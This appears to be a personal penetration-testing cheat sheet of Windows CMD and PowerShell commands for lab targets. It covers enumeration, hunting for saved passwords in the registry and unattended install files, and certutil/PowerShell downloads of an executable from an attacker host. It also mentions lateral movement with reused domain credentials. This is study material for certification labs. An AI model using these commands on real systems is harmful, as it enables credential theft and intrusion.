# Windows command line

The Windows counterpart to [linux.md](linux.md): the commands I reach for once I am on a Windows target, plus the CMD/PowerShell basics to move around. Lab targets only. For escalation see [privilege-escalation.md](privilege-escalation.md).

## Moving around (CMD)

```cmd
cd \ & dir /s /b file.txt      :: find a file by name under the current drive
dir /a                          :: show hidden files
type file.txt                   :: print a file
where <program>                 :: find a program in PATH
cls                             :: clear screen
```

## Moving around (PowerShell)

```powershell
Get-ChildItem -Recurse -Filter *.txt -ErrorAction SilentlyContinue   # find files
Get-Content file.txt
Select-String -Path C:\path\*.config -Pattern "password"             # grep
Get-Command ; Get-Help <cmd>
```

## First five minutes on a Windows target

All read-only.

```cmd
whoami /all                     :: user, groups, privileges (SID, SeImpersonate...)
hostname & systeminfo           :: OS version, patch level, domain
net users                       :: local users
net localgroup administrators   :: who is admin
ipconfig /all                   :: interfaces (a second one = pivot)
route print & arp -a            :: routing and neighbours
netstat -ano                    :: listening ports and owning PID
tasklist /v                     :: processes and their user
schtasks /query /fo LIST /v     :: scheduled tasks
```

Where credentials and leads hide:

```cmd
:: unattended install files, saved creds
dir /s /b C:\unattend.xml C:\sysprep.inf 2>nul
reg query HKLM /f password /t REG_SZ /s      :: passwords in the registry
cmdkey /list                                  :: saved credentials
```

## Users and services

```cmd
net user <name>                 :: detail on a user
sc query                        :: services
sc qc <service>                 :: a service's binary path and config
```

## Networking and transfer

```cmd
:: download a file (see file-transfer.md for more)
certutil -urlcache -f http://<me>/x.exe x.exe
powershell -c "Invoke-WebRequest http://<me>/x.exe -OutFile x.exe"
```

## A note on Active Directory

The eJPT is light on AD, but recognise the signs: a host joined to a domain (`systeminfo` shows the domain), port 88 (Kerberos), 389/636 (LDAP), 445 on a domain controller. Core idea: domain credentials are reused across many machines, so one set of creds plus `crackmapexec`/`evil-winrm` can move you across the network. The TryHackMe Jr Penetration Tester path has the AD basics if you want to go further.

## Reminder

`whoami /all` and `ipconfig /all` first, every time. A second interface means a pivot. Saved credentials, unattended files and the registry are where Windows leaks secrets.
